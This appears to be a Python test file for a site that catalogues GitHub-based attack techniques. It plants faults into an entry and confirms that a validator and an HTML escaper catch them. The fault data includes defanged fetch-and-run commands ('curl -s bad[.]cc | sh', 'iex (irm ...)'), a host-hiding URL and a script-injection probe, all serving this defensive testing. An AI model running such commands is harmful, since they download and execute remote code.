"""Plant one fault at a time in a copy of the library and see that the check names it."""
import html
import json
import pathlib
import re
import shutil
import subprocess
import sys
import tempfile
import unittest

ROOT = pathlib.Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
import build  # noqa: E402
import check  # noqa: E402
import library  # noqa: E402

TARGET = "readme-paste-trap.yaml"
LINE = "report_to:\n- "
FAULTS = {
    "live address": ("[live address]", LINE, LINE + "See https://bad.example.com/x now. "),
    "bare host": ("[live address]", LINE, LINE + "See bad-host.cc now. "),
    "link to a host not on the list": ("[live address]", "url: https://www.jamf.com/", "url: https://evil.example/"),
    "link that hides its host": ("[schema]", "url: https://www.jamf.com/", "url: https://evil.example\\@www.jamf.com/"),
    "raw command": ("[command]", LINE, LINE + "Paste iex (irm bad[.]cc/a) here. "),
    "piped command": ("[command]", LINE, LINE + "curl -s bad[.]cc | sh "),
    "install command": ("[command]", LINE, LINE + "pip install something "),
    "unknown related id": ("[related]", "related:\n", "related:\n- no-such-entry\n"),
    "e-mail": ("[e-mail]", LINE, LINE + "Write to someone@users.example.com "),
    "wallet": ("[wallet]", LINE, LINE + "0x52908400098527886E0F7030069857D2E4169EE7 "),
    "account handle": ("[name]", LINE, LINE + "Run by @some-user "),
    "repository name": ("[name]", LINE, LINE + "See some-user/free-tool "),
    "value outside a closed list": ("[schema]", "evidence_level: followed", "evidence_level: certain"),
    "unknown field": ("[schema]", "status: published", "status: published\nextra: x"),
    "key twice": ("[yaml]", "status: published", "status: published\nstatus: published"),
    "id used twice": ("[id]", "id: readme-paste-trap", "id: star-stuffing"),
    "unknown case": ("[case link]", "case: encrypted-powershell-kit", "case: no-such-case"),
    "word not used here": ("[wording]", LINE, LINE + "A novel trick. "),
    "long dash": ("[wording]", LINE, LINE + "One \u2014 two "),
}


class Faults(unittest.TestCase):
    def check(self, root, *more):
        return subprocess.run([sys.executable, str(ROOT / "check.py"), "--root", str(root), *more],
                              capture_output=True, text=True)

    def copy(self, tmp):
        root = pathlib.Path(tmp) / "copy"
        shutil.copytree(ROOT, root, ignore=shutil.ignore_patterns(".git", "internal", "__pycache__"))
        return root

    def test_clean_copy_passes(self):
        with tempfile.TemporaryDirectory() as tmp:
            # A bad rule is left out by the build, so it does not fail here: that would stop the feeds too.
            self.assertEqual(check.examine(self.copy(tmp))[0], [])

    def test_each_fault_is_named(self):
        for label, (tag, old, new) in FAULTS.items():
            with self.subTest(label), tempfile.TemporaryDirectory() as tmp:
                root = self.copy(tmp)
                path = root / "techniques" / TARGET
                text = path.read_text(encoding="utf-8")
                self.assertIn(old, text)
                path.write_text(text.replace(old, new, 1), encoding="utf-8")
                result = self.check(root)
                self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
                self.assertIn(tag, result.stdout)

    def test_missing_case_file_and_listed_account(self):
        with tempfile.TemporaryDirectory() as tmp:
            root, cases = self.copy(tmp), pathlib.Path(tmp) / "cases-repo"
            for case in library.load(root)[0]["cases"]:
                (cases / "cases" / case).mkdir(parents=True)
                (cases / "cases" / case / "index.md").write_text("x")
            rows = "type,value\nurl,https://github.com/plainname/thing\n"
            (cases / "cases" / "weex-mcp-unclaimed-name" / "indicators.csv").write_text(rows)
            self.assertEqual(check.examine(root, cases)[0], [])
            path = root / "techniques" / TARGET
            path.write_text(path.read_text(encoding="utf-8").replace(LINE, LINE + "Owned by plainname. ", 1), encoding="utf-8")
            (cases / "cases" / "encrypted-powershell-kit" / "index.md").unlink()
            result = self.check(root, "--cases", str(cases))
            self.assertEqual(result.returncode, 1)
            self.assertIn("[name]", result.stdout)
            self.assertIn("[case link]", result.stdout)

    def test_workflow_file_is_valid(self):
        jobs = library.read_yaml(ROOT / ".github/workflows/website.yml")["jobs"]
        # The test libraries stay out of the workflow that publishes: they cannot hold it back or reach its files.
        self.assertEqual(set(jobs), {"build", "publish", "rules"})
        self.assertEqual(jobs["publish"]["needs"], "build")
        # A rule that was left out fails the run after the site is published, and has no say in the publishing.
        self.assertIn(f'"$code" -eq {build.RULES_LEFT_OUT} ', [s for s in jobs["build"]["steps"] if s.get("id") == "site"][0]["run"])
        self.assertIn(f'"$code" -eq {build.WARNED} ', [s for s in jobs["build"]["steps"] if s.get("id") == "site"][0]["run"])
        self.assertEqual(jobs["build"]["outputs"], {"rules": "${{ steps.site.outputs.rules }}", "tests": "${{ steps.tests.outputs.tests }}"})
        self.assertEqual(jobs["rules"]["needs"], ["build", "publish"])
        self.assertEqual(jobs["rules"]["if"], "${{ !cancelled() && (needs.build.outputs.rules != '' || needs.build.outputs.tests != '') }}")
        self.assertIn("exit 1", jobs["rules"]["steps"][0]["run"])
        self.assertEqual({name for name in jobs if "permissions" in jobs[name]}, {"publish"})
        # The check of names and the times in the feeds need the whole history of both repositories.
        self.assertEqual([s["with"]["fetch-depth"] for s in jobs["build"]["steps"] if s.get("uses", "").startswith("actions/checkout@")], [0, 0])
        self.assertNotIn("requirements-test.txt", (ROOT / ".github/workflows/website.yml").read_text())
        other = library.read_yaml(ROOT / ".github/workflows/libraries.yml")
        self.assertEqual(other["permissions"], {"contents": "read"})
        self.assertTrue(other["concurrency"]["group"].startswith("libraries-"))
        self.assertNotIn("pull_request_target", (ROOT / ".github/workflows/libraries.yml").read_text())
        steps = other["jobs"]["libraries"]["steps"]
        self.assertEqual({s["uses"].split("@")[0] for s in steps if "uses" in s}, {"actions/checkout", "actions/setup-python"})
        self.assertTrue([s for s in steps if "unittest" in s.get("run", "")])
        self.assertTrue([s for s in other["jobs"]["libraries"]["steps"] if "-r requirements-test.txt" in s.get("run", "")])
        self.assertFalse([job for job in other["jobs"].values() if "permissions" in job])
        self.assertTrue(all("run" in s or "uses" in s for job in jobs.values() for s in job["steps"]))

    def test_every_artifact_is_on_the_page_and_in_the_export(self):
        files = build.render(ROOT, left_out=check.examine(ROOT)[1], detections=True)
        exported = {x["id"]: x for x in json.loads(files["entries.json"])["entries"]}
        for _, entry in library.load(ROOT)[2]:
            with self.subTest(entry["id"]):
                page = files[f'techniques/{entry["id"]}.html'].decode()
                for artifact in (a for slot in entry["detection"].values() for a in slot):
                    self.assertIn(f"<div>{build.code(artifact['field'])}</div>", page)
                    self.assertIn(f"<div>{build.conditions(artifact['value'])}</div>", page)
                self.assertEqual(exported[entry["id"]]["detection"], entry["detection"])

    def test_text_from_entries_is_escaped(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = self.copy(tmp)
            path = root / "techniques" / TARGET
            path.write_text(path.read_text(encoding="utf-8").replace(
                LINE, LINE + "'<script>alert(1)</script>\" onclick=\"x'\n- ", 1), encoding="utf-8")
            for name, data in build.render(root, left_out=check.examine(root)[1]).items():
                if name.endswith(".html"):
                    self.assertNotIn("<script>alert", data.decode())
                    self.assertNotIn('" onclick="', data.decode())


class Pages(unittest.TestCase):
    """What the pages and the exports say about each entry: its tactics, its GitHub features, its page and its ATT&CK techniques."""

    @classmethod
    def setUpClass(cls):
        cls.site, cls.files = build.Site(ROOT), build.render(ROOT)
        cls.base = cls.site.config["site_url"] + "/"

    def labels(self, x, name):
        known = library.closed_list(self.site.schema, name)
        return [known[key][0] for key in known if key in x[name]]

    def test_every_feature_in_use_has_a_bar_and_a_list_of_its_techniques(self):
        page = self.files["index.html"].decode()
        known = library.closed_list(self.site.schema, "github_feature")
        used = [key for key in known if any(key in x["github_feature"] for x in self.site.entries)]
        bars = re.findall(r'<a href="#([a-z-]+)"><span class="label">([^<]*)</span><span class="bar" style="--share: ([0-9.]+)" aria-hidden="true"></span><span class="value">([0-9]+)<', page)
        number = {key: sum(key in x["github_feature"] for x in self.site.entries) for key in used}
        most = max(number.values())
        self.assertEqual(bars, [(key, build.e(known[key][0]), f"{number[key] / most:.3f}", str(number[key])) for key in sorted(used, key=lambda key: -number[key])])
        worlds = re.findall(r'<section class="world w w-([a-z-]+)" id="([a-z-]+)"><header><h2>([^<]*)</h2><p>([^<]*)</p></header>(.*?)</section>', page)
        self.assertEqual([w[:4] for w in worlds], [(key, key, *map(build.e, known[key])) for key in used])
        for key, *_, inside in worlds:
            rows, _, more = inside.partition('<p class="more">')
            for part, mine in ((rows, lambda x: x["github_feature"][0] == key), (more, lambda x: key in x["github_feature"][1:])):
                self.assertEqual(re.findall(r'<a href="techniques/([^"]+)\.html">([^<]*)</a>', part),
                                 [(x["id"], build.e(x["name"])) for x in self.site.entries if mine(x)], key)
        palette = re.search(r"\n\.w \.art, \.thumb\.w { ([^}]*)}", self.files["assets/style.css"].decode())[1]    # one for every drawing
        self.assertEqual(re.findall(r"(--[a-z]+):", palette), ["--bg", "--ink", "--pop", "--pale", "--bad", "--face"])

    def test_every_technique_has_a_drawing_of_its_own(self):
        import xml.etree.ElementTree as tree
        self.assertEqual({x["id"] for x in self.site.entries} - set(build.art.DRAWINGS), set())
        self.assertEqual(len(set(build.art.DRAWINGS.values())), len(build.art.DRAWINGS))
        for name, inside in build.art.DRAWINGS.items():
            with self.subTest(name):
                tree.fromstring(f"<svg>{inside}</svg>")
                self.assertIn('href="#hk"', inside)
                self.assertNotRegex(inside, r"(?i)https?:|<script|<image|\son[a-z]+=")

    def test_a_technique_page_names_its_tactics_and_facts(self):
        stages = library.closed_list(self.site.schema, "stage")
        for x in self.site.entries:
            with self.subTest(x["id"]):
                page = self.files[f'techniques/{x["id"]}.html'].decode()
                below = page.split("<h1>")[1]
                self.assertIn(f'<div class="scene w w-{x["github_feature"][0]}">', page)
                self.assertEqual(re.findall(r'<li class="at-([a-z-]+)">([^<]*)</li>', below), [(s, build.e(stages[s][0])) for s in x["stage"]])
                facts = {name: html.unescape(value) for name, value in re.findall(r"<div><dt>([^<]*)</dt><dd>([^<]*)</dd></div>", below.partition("</dl>")[0])}
                self.assertEqual(list(facts), ["GitHub feature", "Aimed at"])
                self.assertEqual(facts["GitHub feature"], ", ".join(self.labels(x, "github_feature")))
                self.assertEqual(facts["Aimed at"], ", ".join(self.labels(x, "target")))

    def test_the_bar_of_a_technique_page_leads_to_every_part(self):
        for x in self.site.entries:
            with self.subTest(x["id"]):
                page = self.files[f'techniques/{x["id"]}.html'].decode()
                bar = re.findall(r'<a href="#([a-z-]+)">([^<]*)</a>', re.search(r'<nav class="parts".*?</nav>', page)[0])
                self.assertEqual(bar, re.findall(r'<section id="([a-z-]+)"><h2>([^<]*)</h2>', page))
                self.assertEqual([title for _, title in bar][:2], ["Attack", "Defense"])
                text = html.unescape(re.sub(r"<[^>]*>", " ", page))
                for said in (*x["how_it_works"], *x["variants"], *(s["shows"] for s in x["seen_in"])):
                    self.assertIn(said, text)
                for said in (*x["for_visitors"]["what_to_do"], *x["for_visitors"].get("response", []), *(p["advice"] for p in x.get("prevention", [])),
                             *x["report_to"]):
                    self.assertIn(f"<li>{build.advice(said)}</li>", page)
                    self.assertNotIn("`", build.advice(said))
                self.assertIn(x["summary"], re.sub(r"\s+", " ", text))

    def test_every_tactic_has_a_colour(self):
        style = (ROOT / "site/style.css").read_text(encoding="utf-8")
        for key in library.closed_list(self.site.schema, "stage"):
            name = re.search(rf"\.at-{key} {{ --stage: var\((--[a-z]+)\); }}", style)
            self.assertTrue(name, key)
            self.assertEqual(style.count(f"{name[1]}: #"), 3, key)    # dark, light and print

    def test_the_export_names_the_page_of_each_entry(self):
        for x in json.loads(self.files["entries.json"])["entries"]:
            self.assertEqual(x["url"], f'{self.base}techniques/{x["id"]}.html')
            self.assertIn(x["url"].removeprefix(self.base), self.files)

    def test_the_layer_holds_the_checked_attack_ids_with_their_entries(self):
        layer, wanted = json.loads(self.files["attack-layer.json"]), {}
        for x in self.site.entries:
            for a in x["attack"]:
                if a["check"] == "checked":
                    wanted.setdefault(a["id"], []).append(x)
        self.assertTrue(wanted)
        self.assertEqual(layer["versions"], {"attack": build.ATTACK_VERSION, "navigator": build.NAVIGATOR, "layer": build.LAYER_FORMAT})
        self.assertEqual((layer["name"], layer["domain"]), (self.site.name, "enterprise-attack"))
        self.assertEqual([t["techniqueID"] for t in layer["techniques"]], sorted(wanted))
        for t in layer["techniques"]:
            entries = wanted[t["techniqueID"]]
            self.assertEqual((t["comment"], t["score"]), (", ".join(x["name"] for x in entries), len(entries)))
            self.assertEqual(t["links"], [{"label": x["name"], "url": f'{self.base}techniques/{x["id"]}.html'} for x in entries])
        self.assertGreater(layer["gradient"]["maxValue"], layer["gradient"]["minValue"])
        self.assertGreaterEqual(layer["gradient"]["maxValue"], max(t["score"] for t in layer["techniques"]))
        self.assertIn('<a href="attack-layer.json">', self.files["about.html"].decode())
        self.assertEqual([name for name, data in self.files.items() if b"attack-layer.json" in data], ["about.html"])    # it is no feed of indicators

    def test_an_id_that_was_not_compared_stays_out_of_the_layer(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = pathlib.Path(tmp) / "copy"
            shutil.copytree(ROOT, root, ignore=shutil.ignore_patterns(".git", "internal", "__pycache__"))
            for path in (root / "techniques").glob("*.yaml"):
                path.write_text(path.read_text(encoding="utf-8").replace("check: checked", "check: to be checked"), encoding="utf-8")
            files = build.render(root)
            self.assertNotIn("attack-layer.json", files)
            self.assertNotIn(b"attack-layer.json", files["about.html"])
            path = root / "techniques" / TARGET
            path.write_text(path.read_text(encoding="utf-8").replace("check: to be checked", "check: checked", 1), encoding="utf-8")
            layer = json.loads(build.render(root)["attack-layer.json"])
            self.assertEqual([t["techniqueID"] for t in layer["techniques"]], [library.read_yaml(path)["attack"][0]["id"]])


if __name__ == "__main__":
    unittest.main()
